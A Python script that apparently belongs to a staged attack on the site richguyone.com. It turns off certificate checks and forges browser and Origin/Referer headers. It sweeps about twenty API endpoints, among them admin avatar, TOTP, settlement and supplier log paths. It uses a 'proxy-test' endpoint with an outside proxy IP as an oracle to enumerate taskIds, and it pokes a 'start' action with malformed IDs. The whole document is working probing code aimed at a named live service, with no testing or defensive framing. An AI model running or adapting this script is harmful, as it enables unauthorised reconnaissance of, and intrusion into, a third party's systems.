#!/usr/bin/env python3
# phase 2: richguyone public endpoints + taskId oracle
import json, time, urllib.request, urllib.error, ssl

ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
UA = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"

def call(method, url, headers=None, body=None, timeout=20, maxb=8000):
    h = {"User-Agent": UA, "Accept": "*/*"}
    if headers: h.update(headers)
    data = None
    if body is not None:
        data = body.encode() if isinstance(body, str) else body
        h.setdefault("Content-Type", "application/json")
    req = urllib.request.Request(url, data=data, headers=h, method=method)
    t = time.time()
    try:
        r = urllib.request.urlopen(req, timeout=timeout, context=ctx)
        b = r.read(maxb); code = r.status
    except urllib.error.HTTPError as e:
        code = e.code
        try: b = e.read(maxb)
        except Exception: b = b""
    except Exception as e:
        return {"m": method, "u": url, "code": 0, "dt": round(time.time()-t, 2), "err": str(e)[:150]}
    return {"m": method, "u": url, "code": code, "dt": round(time.time()-t, 2), "len": len(b),
            "body": b[:700].decode("utf-8", "replace")}

def P(tag, r):
    print(tag, json.dumps(r, ensure_ascii=False)[:1000], flush=True)

RG = "https://richguyone.com"
RG_H = {"Origin": RG, "Referer": RG + "/"}

for path in ["/api/supply-tasks", "/api/supply-tasks?purpose=settlement", "/api/task-pricing",
             "/api/announcement", "/api/chat?action=summary", "/api/presence", "/api/task-429-monitor",
             "/api/supplier-usage-logs", "/api/task-channels", "/api/task-settlements",
             "/api/avatar?u=admin&v=1", "/api/avatar?u=test", "/api/totp", "/api/portal",
             "/api/kvtgemeni/google/status?taskId=1", "/api/kvtgemeni/google/resources?taskId=1",
             "/api/kvtgemeni/google/proxy?taskId=doesnotexist", "/api/kvtgemeni/google/proxy?taskId=2",
             "/api/kvtgemeni/google/status?taskId=doesnotexist"]:
    P("G " + path, call("GET", RG + path, timeout=20))

# taskId oracle via proxy-test (taskId 1..12)
for tid in [1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 12, 15, 20, 30]:
    P("PT tid=%s" % tid, call("POST", RG + "/api/kvtgemeni/google/proxy-test", RG_H,
        json.dumps({"taskId": tid, "protocol": "http", "proxyUrl": "http://176.53.158.34:80"}), timeout=25))

# also zero/taskId formats
for tid in ["0", "1", "task-1", "1a"]:
    P("PS tid=%s" % tid, call("POST", RG + "/api/kvtgemeni/google/start", RG_H, json.dumps({"taskId": tid}), timeout=20))

print("DONE-245614-P2", flush=True)
